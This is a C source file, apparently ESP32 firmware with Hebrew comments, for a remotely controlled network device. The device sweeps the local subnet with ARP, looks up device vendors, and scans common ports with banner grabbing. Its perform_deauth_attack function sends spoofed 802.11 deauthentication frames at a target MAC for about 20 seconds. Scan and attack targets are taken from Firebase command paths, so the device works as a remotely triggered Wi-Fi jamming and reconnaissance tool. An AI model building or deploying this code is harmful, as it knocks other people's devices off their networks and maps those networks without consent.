#include <string.h>
#include <stdio.h>
#include <stdlib.h>
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "esp_system.h"
#include "esp_wifi.h"
#include "esp_event.h"
#include "esp_log.h"
#include "nvs_flash.h"
#include "esp_http_client.h"
#include "esp_tls.h"
#include "esp_crt_bundle.h"
#include "cJSON.h"
#include "lwip/etharp.h"
#include "lwip/ip4_addr.h"
#include "lwip/inet.h"
#include "lwip/sockets.h"
#include "tcpip_adapter.h"
#include "driver/gpio.h"
#include "driver/i2c.h"

#include "wifi_connect.h"
#include "firebase_client.h"
#include "public_ip.h"
#include "u8g2.h"
#include "u8g2_esp32_hal.h"

static const char *TAG = "Network_Scanner";

// הגדרות API ו-I2C
#define MAC_LOOKUP_SERVER_ADDRESS "https://api.macvendors.com/"
#define MAX_VENDOR_NAME_SIZE 64
#define I2C_MASTER_SCL_IO 22
#define I2C_MASTER_SDA_IO 21
#define I2C_MASTER_NUM    I2C_NUM_0
#define I2C_MASTER_FREQ_HZ 400000

u8g2_t u8g2;

// משתנים למניעת חזרות מיותרות
char last_command_ip[20] = "NONE";
char last_attack_mac[20] = "NONE";

// --- אתחול מסך OLED ---
void i2c_master_init(void) {
    i2c_config_t conf = {
        .mode = I2C_MODE_MASTER,
        .sda_io_num = I2C_MASTER_SDA_IO,
        .scl_io_num = I2C_MASTER_SCL_IO,
        .sda_pullup_en = GPIO_PULLUP_ENABLE,
        .scl_pullup_en = GPIO_PULLUP_ENABLE,
        .master.clk_speed = I2C_MASTER_FREQ_HZ,
    };
    i2c_param_config(I2C_MASTER_NUM, &conf);
    i2c_driver_install(I2C_MASTER_NUM, conf.mode, 0, 0, 0);
}

void update_display(const char *line1, const char *line2) {
    u8g2_ClearBuffer(&u8g2);
    u8g2_SetFont(&u8g2, u8g2_font_6x10_tf);
    u8g2_DrawStr(&u8g2, 2, 15, line1);
    if(line2) u8g2_DrawStr(&u8g2, 2, 35, line2);
    u8g2_SendBuffer(&u8g2);
}

// --- פונקציית המרת מחרוזת MAC לביטים ---
void parse_mac_string(const char *str, uint8_t *mac) {
    unsigned int temp[6];
    if (sscanf(str, "%x:%x:%x:%x:%x:%x", 
               &temp[0], &temp[1], &temp[2], &temp[3], &temp[4], &temp[5]) == 6) {
        for (int i = 0; i < 6; i++) mac[i] = (uint8_t)temp[i];
    }
}

// --- התקפת Deauth (פונקציית ה-"Bomb") ---
void perform_deauth_attack(const char *target_mac_str) {
    ESP_LOGW(TAG, "!!! BOMB ATTACK ON: %s !!!", target_mac_str);
    update_display("ATTACKING:", target_mac_str);

    wifi_ap_record_t ap_info;
    if (esp_wifi_sta_get_ap_info(&ap_info) != ESP_OK) {
        ESP_LOGE(TAG, "Failed to get AP info for attack");
        return;
    }

    uint8_t target_mac[6];
    parse_mac_string(target_mac_str, target_mac);

    // בניית חבילת ניתוק (Deauthentication Frame)
    uint8_t packet[26] = {
        0xC0, 0x00, 0x3A, 0x01, // Frame Control + Duration
        target_mac[0], target_mac[1], target_mac[2], target_mac[3], target_mac[4], target_mac[5], // Target
        ap_info.bssid[0], ap_info.bssid[1], ap_info.bssid[2], ap_info.bssid[3], ap_info.bssid[4], ap_info.bssid[5], // Source
        ap_info.bssid[0], ap_info.bssid[1], ap_info.bssid[2], ap_info.bssid[3], ap_info.bssid[4], ap_info.bssid[5], // BSSID
        0x00, 0x00, // Sequence
        0x07, 0x00  // Reason Code
    };

    // ביצוע ההתקפה למשך כ-20 שניות
    int duration_loops = 200; // 200 * 100ms = 20 seconds
    for (int i = 0; i < duration_loops; i++) { 
        for (int k = 0; k < 10; k++) {
            esp_wifi_80211_tx(ESP_IF_WIFI_STA, packet, sizeof(packet), true);
        }
        vTaskDelay(pdMS_TO_TICKS(100)); // השהייה למניעת קריסת Watchdog
        if (i % 10 == 0) ESP_LOGI(TAG, "Bombing... %d%%", (i * 100) / duration_loops);
    }

    ESP_LOGI(TAG, "Attack Finished.");
    // איפוס הפקודה בפיירבייס
    firebase_set_data("commands/attack_target", "NONE"); 
    
    update_display("Attack Finished", "Returning to Scan");
    vTaskDelay(pdMS_TO_TICKS(2000));
}

// --- זיהוי יצרן (HTTP) ---
void get_vendor_from_web(char* mac, char* vendor_out){
    char r_url[512];
    snprintf(r_url, sizeof(r_url), "%s%s", MAC_LOOKUP_SERVER_ADDRESS, mac);
    
    esp_http_client_config_t config = {
        .url = r_url, 
        .timeout_ms = 4000, 
        .crt_bundle_attach = esp_crt_bundle_attach,
        .method = HTTP_METHOD_GET
    };
    
    esp_http_client_handle_t client = esp_http_client_init(&config);
    strcpy(vendor_out, "Unknown Vendor"); 

    if (client) {
        esp_err_t err = esp_http_client_perform(client);
        if (err == ESP_OK) {
            int len = esp_http_client_read(client, vendor_out, MAX_VENDOR_NAME_SIZE - 1);
            if (len > 0) vendor_out[len] = '\0';
        } else {
             ESP_LOGW(TAG, "Vendor lookup warning: %s", esp_err_to_name(err));
        }
        esp_http_client_cleanup(client);
    }
}

// --- Nmap Scan ---
void perform_targeted_port_scan(const char *target_ip) {
    ESP_LOGI(TAG, "Scanning Ports on %s", target_ip);
    update_display("Port Scanning:", target_ip);
    
    // עדכון סטטוס התחלתי
    firebase_set_data("scan_results/last_scan", "{\"status\":\"Scanning...\"}");

    int ports[] = {21, 22, 80, 443, 445, 3389, 8080};
    int num_ports = sizeof(ports) / sizeof(ports[0]);
    
    cJSON *res = cJSON_CreateObject();
    cJSON_AddStringToObject(res, "ip", target_ip);
    cJSON_AddStringToObject(res, "status", "Completed");

    for (int i = 0; i < num_ports; i++) {
        struct sockaddr_in dest_addr;
        dest_addr.sin_family = AF_INET;
        dest_addr.sin_port = htons(ports[i]);
        dest_addr.sin_addr.s_addr = inet_addr(target_ip);

        int sock = socket(AF_INET, SOCK_STREAM, IPPROTO_IP);
        if (sock < 0) continue;
        
        struct timeval tv = { .tv_sec = 0, .tv_usec = 400000 }; // 400ms timeout
        setsockopt(sock, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));

        char key[10]; sprintf(key, "p%d", ports[i]);
        
        // ניסיון התחברות
        if (connect(sock, (struct sockaddr *)&dest_addr, sizeof(dest_addr)) == 0) {
            cJSON_AddStringToObject(res, key, "OPEN");
            
            // ניסיון למשיכת באנר (אופציונלי)
            if (ports[i] == 80 || ports[i] == 8080) {
                send(sock, "HEAD / HTTP/1.0\r\n\r\n", 19, 0);
                char banner[64] = {0};
                if(recv(sock, banner, sizeof(banner)-1, 0) > 0) {
                    char info_key[20]; sprintf(info_key, "info_%d", ports[i]);
                    cJSON_AddStringToObject(res, info_key, banner);
                }
            }
        } else {
            cJSON_AddStringToObject(res, key, "CLOSED");
        }
        close(sock);
        vTaskDelay(pdMS_TO_TICKS(10));
    }
    
    char *json = cJSON_PrintUnformatted(res);
    firebase_set_data("scan_results/last_scan", json);
    free(json); cJSON_Delete(res);
    
    // איפוס פקודה
    firebase_set_data("commands/scan_target", "NONE");
}

// --- בדיקת פקודות ---
void check_for_remote_commands() {
    // 1. Scan Command
    char *cmd_ip = firebase_get_data("commands/scan_target");
    if (cmd_ip && strcmp(cmd_ip, "NONE") != 0 && strlen(cmd_ip) > 6) {
        if (strcmp(cmd_ip, last_command_ip) != 0) {
            strncpy(last_command_ip, cmd_ip, 19);
            perform_targeted_port_scan(cmd_ip);
        }
    }
    if (cmd_ip) free(cmd_ip);

    // 2. Attack Command
    char *cmd_mac = firebase_get_data("commands/attack_target");
    if (cmd_mac && strcmp(cmd_mac, "NONE") != 0 && strlen(cmd_mac) > 10) {
         if (strcmp(cmd_mac, last_attack_mac) != 0) {
            strncpy(last_attack_mac, cmd_mac, 19);
            perform_deauth_attack(cmd_mac);
         }
    }
    if (cmd_mac) free(cmd_mac);
}

// --- סריקת רשת (ARP) - הלוגיקה המקורית והמלאה ---
void send_arp_full_scan(char * from_ip) {
    void * netif = NULL; 
    tcpip_adapter_get_netif(0, &netif);
    struct netif *netif_interface = (struct netif *)netif;
    
    update_display("Status: Sending ARP", "Please Wait...");
    
    // שלב 1: שליחת בקשות לכל הרשת
    for (int i = 1; i < 255; i++) {
        if (i % 40 == 0) check_for_remote_commands(); // בדיקת פקודות תוך כדי
        
        char test[32]; sprintf(test, "%s%d", from_ip, i);
        ip_addr_t test_ip; ipaddr_aton(test, &test_ip);
        etharp_request(netif_interface, (ip4_addr_t*)&test_ip);
        vTaskDelay(pdMS_TO_TICKS(10));
    }
    
    vTaskDelay(pdMS_TO_TICKS(500)); // המתנה לתשובות
    update_display("Status: Collecting", "Analyzing Devices...");

    // שלב 2: איסוף התשובות מטבלת ה-ARP
    for (int i = 1; i < 255; i++) {
        char test[32]; sprintf(test, "%s%d", from_ip, i);
        ip_addr_t test_ip; ipaddr_aton(test, &test_ip);
        ip4_addr_t *ipaddr_ret = NULL; 
        struct eth_addr *eth_ret = NULL;
        
        // בדיקה אם הכתובת קיימת בטבלה
        if (etharp_find_addr(NULL, (ip4_addr_t*)&test_ip, &eth_ret, (const ip4_addr_t**)&ipaddr_ret) >= 0) {
            char mac[20];
            char final_name[MAX_VENDOR_NAME_SIZE] = {0}; 
            
            sprintf(mac, "%02X:%02X:%02X:%02X:%02X:%02X",
                    eth_ret->addr[0], eth_ret->addr[1], eth_ret->addr[2],
                    eth_ret->addr[3], eth_ret->addr[4], eth_ret->addr[5]);
            
            // עדכון ראשוני (מהיר)
            // firebase_send_device(ipaddr_ntoa(&test_ip), mac, "Identifying...");
            
            // שליפת יצרן
            get_vendor_from_web(mac, final_name);
            
            // עדכון סופי בפיירבייס
            firebase_send_device(ipaddr_ntoa(&test_ip), mac, final_name);
            
            ESP_LOGI(TAG, "Device Found: IP=%s MAC=%s Vendor=%s", test, mac, final_name);
            vTaskDelay(pdMS_TO_TICKS(50));
        }
    }
}

// --- משימה ראשית ---
static void scanner_task(void *pvParameters) {
    char ip_prefix[16] = "192.168.1.";
    tcpip_adapter_ip_info_t ip_info;
    
    // המתנה לחיבור יציב
    vTaskDelay(pdMS_TO_TICKS(4000));

    if (tcpip_adapter_get_ip_info(0, &ip_info) == ESP_OK) {
        char *ip_str = ip4addr_ntoa(&ip_info.ip);
        char *last_dot = strrchr(ip_str, '.');
        if (last_dot) {
            int len = last_dot - ip_str + 1;
            strncpy(ip_prefix, ip_str, len); ip_prefix[len] = '\0';
        }
    }

    int loop_count = 0;
    while (1) {
        // בדיקת פקודות לפני תחילת סריקה
        update_display("Status: Idle", "Checking Cmds...");
        check_for_remote_commands();

        // בדיקת IP ציבורי כל 5 סבבים
        if (loop_count++ > 5) {
             char *pub = (char*)fetch_public_ip();
             if(pub) {
                 firebase_set_router_ip(pub);
                 update_display("Router IP:", pub);
                 vTaskDelay(pdMS_TO_TICKS(2000));
             }
             loop_count = 0;
        }

        // ביצוע סריקת ARP מלאה
        send_arp_full_scan(ip_prefix);
        
        vTaskDelay(pdMS_TO_TICKS(2000));
    }
}

void app_main() {
    // אתחול זיכרון
    esp_err_t ret = nvs_flash_init();
    if (ret == ESP_ERR_NVS_NO_FREE_PAGES || ret == ESP_ERR_NVS_NEW_VERSION_FOUND) {
        ESP_ERROR_CHECK(nvs_flash_erase());
        ret = nvs_flash_init();
    }
    ESP_ERROR_CHECK(ret);
    
    // אתחול חומרה
    i2c_master_init();
    
    u8g2_esp32_hal_t u8g2_hal = { .sda_pin = I2C_MASTER_SDA_IO, .scl_pin = I2C_MASTER_SCL_IO };
    u8g2_esp32_hal_init(u8g2_hal);
    u8g2_Setup_sh1106_i2c_128x64_noname_f(&u8g2, U8G2_R0, u8g2_esp32_i2c_byte_cb, u8g2_esp32_gpio_and_delay_cb);
    u8g2_InitDisplay(&u8g2);
    u8g2_SetPowerSave(&u8g2, 0);

    // חיבור ל-WiFi
    wifi_init_sta();
    
    // הרצת המשימה הראשית
    xTaskCreate(scanner_task, "scan", 16384, NULL, 5, NULL);
}